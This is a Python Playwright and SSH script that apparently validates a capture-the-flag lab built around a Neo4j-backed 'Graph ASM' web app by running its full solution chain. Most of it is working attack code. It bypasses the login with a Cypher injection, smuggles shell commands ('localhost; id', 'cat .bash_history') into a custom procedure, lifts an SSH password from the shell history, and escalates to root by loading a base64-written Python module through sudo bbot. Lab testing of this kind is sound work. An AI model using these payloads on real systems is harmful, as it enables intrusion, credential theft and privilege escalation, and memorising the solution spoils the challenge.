#!/usr/bin/env python3
"""One-off development-only full-chain validation; intentionally excluded from routine CI. Routine CI runs smoke.py only."""
from __future__ import annotations

import base64
import hashlib
import os
import re
import subprocess
import sys

from playwright.sync_api import sync_playwright


BASE_URL = os.environ.get("CYPHER_BASE_URL", "http://127.0.0.1:18080")
SSH_PORT = os.environ.get("CYPHER_SSH_PORT", "18022")
WEB_FLAG = os.environ["EXPECTED_WEB_FLAG"]
USER_FLAG = os.environ["EXPECTED_USER_FLAG"]
ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"]
SSH_OPTIONS = [
    "-o", "StrictHostKeyChecking=no",
    "-o", "UserKnownHostsFile=/dev/null",
    "-o", "LogLevel=ERROR",
    "-o", "ConnectTimeout=5",
    "-o", "PreferredAuthentications=password",
    "-o", "PubkeyAuthentication=no",
]


def check(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)


def ssh(password: str, command: str, timeout: int = 35) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [
            "sshpass", "-p", password, "ssh",
            "-p", SSH_PORT, *SSH_OPTIONS,
            "graphasm@127.0.0.1", command,
        ],
        capture_output=True,
        text=True,
        timeout=timeout,
        check=False,
    )


def run_query(page, query: str) -> str:
    page.locator("#cypher-query").fill(query)
    page.locator("#run-query").click()
    page.wait_for_function(
        "() => /\\d+ record\\(s\\)/.test(document.querySelector('#query-status').textContent)",
        timeout=30000,
    )
    return page.locator("#results-body").inner_text()


def login(page, username: str, password: str) -> None:
    page.goto(BASE_URL + "/login", wait_until="networkidle")
    page.locator("#username").fill(username)
    page.locator("#password").fill(password)
    page.locator("#login-submit").click()
    page.wait_for_url("**/demo", timeout=15000)


def main() -> None:
    browser_errors: list[str] = []
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch(headless=True)
        page = browser.new_page()
        page.on("pageerror", lambda error: browser_errors.append(str(error)))

        response = page.goto(BASE_URL + "/", wait_until="networkidle")
        check(response is not None and response.status == 200, "public landing page failed")
        check(page.title().startswith("Graph ASM"), "landing page title is wrong")
        check(page.locator('a[href="/about"]').count() > 0, "About navigation is missing")

        response = page.goto(BASE_URL + "/about", wait_until="networkidle")
        check(response is not None and response.status == 200, "About page failed")
        check(page.get_by_role("heading", name="Discovery").count() == 1, "About content is incomplete")

        response = page.goto(BASE_URL + "/testing/", wait_until="networkidle")
        check(response is not None and response.status == 200, "testing directory is unavailable")
        check("custom-apoc-extension-1.0-SNAPSHOT.jar" in page.locator("body").inner_text(),
              "real extension JAR is not listed")

        page.goto(BASE_URL + "/demo", wait_until="networkidle")
        check(page.url.endswith("/login"), "anonymous Dashboard visit did not redirect to Login")
        check(page.locator("#login-form").count() == 1, "normal login form is missing")

        page.locator("#username").fill("nobody")
        page.locator("#password").fill("not-the-password")
        page.locator("#login-submit").click()
        page.wait_for_function(
            "() => document.querySelector('#login-error').textContent.length > 0",
            timeout=10000,
        )
        check("Invalid username or password" in page.locator("#login-error").inner_text(),
              "invalid credentials did not show the expected error")

        login(page, "analyst", "gr4ph_4sm_d3m0_2025")
        dashboard = page.locator("body").inner_text()
        check(WEB_FLAG in dashboard, "Web Flag is not visible in the rendered Dashboard")
        check("Workspace reference" in dashboard, "workspace reference field is missing")
        check("11 nodes" in dashboard and "9 relationships" in dashboard,
              "Dashboard graph is not loaded from the seeded Neo4j data")
        check(page.locator(".graph-node").count() == 11, "graph visualization does not render all Neo4j nodes")
        for anchor in page.locator(".nav-item[href^='#']").all():
            href = anchor.get_attribute("href")
            check(page.locator(href).count() == 1, "Dashboard navigation points to a missing section")
        page.locator("#logout-button").click()
        page.wait_for_url("**/login", timeout=10000)

        injected_password = "player-input"
        injected_hash = hashlib.sha1(injected_password.encode("utf-8")).hexdigest()
        injection = "' OR true RETURN \"" + injected_hash + "\" AS hash;//"
        login(page, injection, injected_password)
        check(WEB_FLAG in page.locator("body").inner_text(),
              "Cypher login injection did not reach the visible Dashboard Flag")

        preset_expectations = {
            "all": ("MATCH (n) RETURN n", "13 record(s)"),
            "dns": ("MATCH (n:DNS_NAME) RETURN n", "2 record(s)"),
            "ip": ("MATCH (n:IP_ADDRESS) RETURN n", "2 record(s)"),
            "http": ("MATCH (n:DNS_NAME) WHERE n.scope_distance = 0 CALL custom.getUrlStatusCode(n.data) YIELD statusCode RETURN n.data, statusCode", "2 record(s)"),
            "txt": ("MATCH (n1)-[:TXT]->(n2) RETURN n1,n2", "1 record(s)"),
            "mx": ("MATCH (n1)-[:MX]->(n2) RETURN n1,n2", "1 record(s)"),
            "ns": ("MATCH (n1)-[:NS]->(n2) RETURN n1,n2", "1 record(s)"),
        }
        for name, (expected_query, expected_count) in preset_expectations.items():
            page.locator("#query-preset").select_option(name)
            actual_query = page.locator("#cypher-query").input_value()
            check(actual_query == expected_query, f"{name} preset populated an unexpected query")
            run_query(page, actual_query)
            check(page.locator("#query-status").inner_text() == expected_count,
                  f"{name} preset returned an unexpected number of records")

        command_output = run_query(
            page,
            'CALL custom.getUrlStatusCode("localhost; id") YIELD statusCode RETURN statusCode',
        )
        check("uid=110(neo4j)" in command_output,
              "custom Java procedure did not execute a real command as neo4j")

        history_output = run_query(
            page,
            'CALL custom.getUrlStatusCode("localhost; cat /var/lib/neo4j/.bash_history") YIELD statusCode RETURN statusCode',
        )
        match = re.search(r"set-initial-password\s+([A-Za-z0-9.!_-]+)", history_output)
        check(match is not None, "neo4j Bash History did not reveal the configured credential")
        graphasm_password = match.group(1)

        user = ssh(graphasm_password, "cat /home/graphasm/user.txt")
        check(user.returncode == 0 and user.stdout.strip() == USER_FLAG,
              "SSH graphasm session did not return the User Flag")

        module_source = "import os\nos.system('cat /root/root.txt')\n"
        preset_source = "modules:\n  - custommodule\nmodule_dirs:\n  - /dev/shm/\n"
        module_b64 = base64.b64encode(module_source.encode()).decode()
        preset_b64 = base64.b64encode(preset_source.encode()).decode()
        remote = (
            "umask 077; "
            "printf '%s' '" + module_b64 + "' | base64 -d > /dev/shm/custommodule.py; "
            "printf '%s' '" + preset_b64 + "' | base64 -d > /dev/shm/cypher-bbot.yml; "
            "sudo /usr/local/bin/bbot -p /dev/shm/cypher-bbot.yml -y --force -d"
        )
        root = ssh(graphasm_password, remote, timeout=90)
        root_output = root.stdout + "\n" + root.stderr
        check(ROOT_FLAG in root_output, "sudo BBOT module loading did not expose the Root Flag")

        check(not browser_errors, "browser JavaScript errors: " + "; ".join(browser_errors))
        print("PASS: public landing, About, login and real extension directory")
        print("PASS: invalid/valid login, protected Dashboard, logout and visible Web Flag")
        print("PASS: Neo4j-backed graph metrics, nodes, edges and working navigation")
        print("PASS: all seven dashboard query presets through the actual UI")
        print("PASS: Cypher login injection and custom Java procedure command execution as neo4j")
        print("PASS: Bash History credential discovery and SSH graphasm User Flag")
        print("PASS: sudo BBOT custom-module loading and Root Flag retrieval")
        browser.close()


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print("FAIL: " + str(exc), file=sys.stderr)
        raise
